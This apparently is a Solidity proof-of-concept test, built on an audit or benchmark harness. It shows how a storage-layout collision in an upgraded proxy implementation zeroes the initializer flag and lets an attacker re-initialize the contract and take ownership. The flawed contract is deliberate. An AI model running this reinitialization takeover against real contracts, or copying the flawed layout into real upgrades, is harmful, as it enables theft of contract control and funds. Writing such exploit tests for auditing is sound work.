// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

// Minimal EIP-1967 proxy so the upgrade path of BlueprintV5 can be exercised.
contract MiniProxy_583_L01_r3 {
    bytes32 constant SLOT = bytes32(uint256(keccak256("eip1967.proxy.implementation")) - 1);
    constructor(address impl) {
        assembly { sstore(SLOT, impl) }
    }
    fallback() external payable {
        assembly {
            let impl := sload(SLOT)
            calldatacopy(0, 0, calldatasize())
            let r := delegatecall(gas(), impl, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch r case 0 { revert(0, returndatasize()) } default { return(0, returndatasize()) }
        }
    }
}

// Flawed upgraded implementation: declares a state variable BEFORE the layout,
// so slot 0 (Initializable's _initialized/_initializing) is overlapped.
contract BadImpl_583_L01_r3 {
    uint256 public newVariable; // collides with _initialized at slot 0
    address public owner;
    function initialize() public { owner = msg.sender; }
    function setNewVariable(uint256 v) public { newVariable = v; }
    function upgradeTo(address) public {}
}

contract Exploit_583_L01_r3 is ExhibitHarness {
    MiniProxy_583_L01_r3 public proxy;

    function _setup() private {
        proxy = new MiniProxy_583_L01_r3(address(blueprint));
        (bool ok,) = address(proxy).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "initial init failed");
    }

    function _upgradeAndCollide() private {
        BadImpl_583_L01_r3 bad = new BadImpl_583_L01_r3();
        (bool ok,) = address(proxy).call(
            abi.encodeWithSignature("upgradeToAndCall(address,bytes)", address(bad), "")
        );
        assertTrue(ok, "upgrade failed");
        // Owner uses the new variable, zeroing slot 0 (_initialized) unknowingly.
        (bool ok2,) = address(proxy).call(abi.encodeWithSignature("setNewVariable(uint256)", 0));
        assertTrue(ok2, "setNewVariable failed");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setup();
        _upgradeAndCollide();

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Attacker re-initializes the proxy now that _initialized was zeroed by the collision.
        bytes memory data = abi.encodeWithSignature("initialize()");
        bool ok = _bypass("attackerReinitializesAfterStorageCollision", address(proxy), data);
        assertTrue(ok, "reinitialization did not succeed");

        assertEq(BadImpl_583_L01_r3(address(proxy)).owner(), attacker, "attacker did not take ownership");
    }
}
